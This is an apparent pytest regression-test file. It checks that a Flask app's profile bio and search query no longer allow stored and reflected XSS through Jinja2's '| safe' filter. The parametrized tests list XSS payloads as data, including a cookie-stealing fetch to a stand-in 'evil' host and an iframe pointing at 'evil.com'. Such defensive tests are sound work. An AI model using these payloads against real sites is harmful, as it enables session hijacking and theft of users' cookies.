"""
H-05 / H-06 — XSS (stored + reflected) regression tests.

Both bugs are `| safe` filter abuse:
  profile.html:11   {{ user.bio | safe }}     → stored XSS
  search.html:14    {{ query | safe }}        → reflected XSS

`| safe` tells Jinja2 "trust me, this is already escaped" — which is a lie
when the value came from a user. With autoescaping re-enabled (the default),
`<script>` renders as `&lt;script&gt;`: visible text, inert code.

Fix: remove `| safe`. One-word change per template.
"""
import pathlib
import pytest
from models import db


PROJECT_ROOT = pathlib.Path(__file__).parent.parent


# ─── H-05 Stored XSS: profile bio ────────────────────────────────────────────

@pytest.mark.parametrize("payload,must_escape", [
    ("<script>alert(1)</script>", "&lt;script&gt;"),
    ("<img src=x onerror=alert(1)>", "&lt;img"),
    ('<svg onload="fetch(`//evil/${document.cookie}`)">', "&lt;svg"),
    ("'><script>alert(1)</script>", "&lt;script&gt;"),
    ('<a href="javascript:alert(1)">click</a>', "&lt;a"),
    ('<iframe src="//evil.com"></iframe>', "&lt;iframe"),
])
def test_bio_script_escaped(client, regular_user, payload, must_escape):
    """Set a malicious bio, render the profile, assert the tag is escaped
    in the HTML and the raw payload does NOT appear verbatim."""
    regular_user.bio = payload
    db.session.commit()

    resp = client.get(f'/profile/{regular_user.id}')
    assert resp.status_code == 200
    html = resp.data.decode()

    # The escaped form IS present
    assert must_escape in html, \
        f"escaped form {must_escape!r} not found — autoescape may be off"
    # The raw tag is NOT present. We look for the opening-tag-with-angle-
    # bracket specifically, since the inner text (e.g. `alert(1)`) is fine
    # as literal text — it's the tag boundaries that matter.
    raw_tag = payload.split('>')[0] + '>'
    assert raw_tag not in html, \
        f"raw tag {raw_tag!r} found in HTML — XSS still live"


def test_bio_plain_text_unchanged(client, regular_user):
    """Benign bios render identically — autoescape is a no-op on plain text."""
    regular_user.bio = "Just a regular bio with no HTML."
    db.session.commit()

    resp = client.get(f'/profile/{regular_user.id}')
    assert b'Just a regular bio with no HTML.' in resp.data


def test_bio_html_chars_escaped_but_readable(client, regular_user):
    """A bio that innocently uses < > & is escaped in source but renders
    correctly in the browser — this is the intended behaviour."""
    regular_user.bio = "I <3 Python & Flask"
    db.session.commit()

    resp = client.get(f'/profile/{regular_user.id}')
    html = resp.data.decode()
    # Source contains the escaped forms
    assert 'I &lt;3 Python &amp; Flask' in html
    # NOT the raw forms (that would mean double-display or no-escape)
    assert 'I <3 Python & Flask' not in html


# ─── H-06 Reflected XSS: search query ────────────────────────────────────────

@pytest.mark.parametrize("q,must_escape", [
    ("<script>alert(1)</script>", "&lt;script&gt;"),
    ("<img src=x onerror=alert(document.cookie)>", "&lt;img"),
    ("'><svg/onload=alert(1)>", "&lt;svg"),
    ("<body onload=alert(1)>", "&lt;body"),
])
def test_search_query_escaped(logged_in_client, q, must_escape):
    resp = logged_in_client.get('/tasks/search', query_string={'q': q})
    assert resp.status_code == 200
    html = resp.data.decode()

    assert must_escape in html
    raw_tag = q.split('>')[0] + '>'
    assert raw_tag not in html


def test_search_plain_query_works(logged_in_client, sample_task):
    """Searching for a real task title still works and the title is shown."""
    resp = logged_in_client.get('/tasks/search', query_string={'q': 'Sample'})
    assert resp.status_code == 200
    assert b'Sample task' in resp.data
    assert b'Results for: Sample' in resp.data


def test_search_empty_query(logged_in_client):
    """Empty query → no 'Results for' header, no error."""
    resp = logged_in_client.get('/tasks/search', query_string={'q': ''})
    assert resp.status_code == 200


# ─── Source guard: `| safe` must not reappear on user-controlled values ──────

def test_no_safe_filter_on_user_content_in_profile_template():
    """
    Parse the template text and assert `| safe` is not applied to user.bio.
    This catches a future PR that re-adds the filter "to support rich text"
    without going through bleach first. We allow `| safe` on OTHER values
    (server-generated content) — only user-controlled fields are forbidden.
    """
    src = (PROJECT_ROOT / 'templates' / 'profile.html').read_text()
    # Strip Jinja comments first — the security comment mentions the old code
    import re
    src_no_comments = re.sub(r'\{#.*?#\}', '', src, flags=re.DOTALL)

    # Crude but effective: user.bio must never be followed by |safe
    assert not re.search(r'user\.bio\s*\|\s*safe', src_no_comments), \
        "user.bio | safe found in profile.html — stored XSS reintroduced"


def test_no_safe_filter_on_query_in_search_template():
    src = (PROJECT_ROOT / 'templates' / 'search.html').read_text()
    import re
    src_no_comments = re.sub(r'\{#.*?#\}', '', src, flags=re.DOTALL)
    assert not re.search(r'\bquery\s*\|\s*safe', src_no_comments), \
        "query | safe found in search.html — reflected XSS reintroduced"


def test_no_safe_filter_anywhere_in_templates():
    """
    Broader guard: scan ALL templates for ANY `| safe` usage. If one is
    genuinely needed in future (server-side-sanitized HTML), this test
    should be updated with an explicit exemption and a comment pointing
    to the bleach.clean() call that makes it safe.
    """
    import re
    for tpl in (PROJECT_ROOT / 'templates').glob('*.html'):
        src = tpl.read_text()
        src_no_comments = re.sub(r'\{#.*?#\}', '', src, flags=re.DOTALL)
        matches = re.findall(r'\|\s*safe\b', src_no_comments)
        assert not matches, \
            f"{tpl.name} uses | safe ({len(matches)}x) — review required"
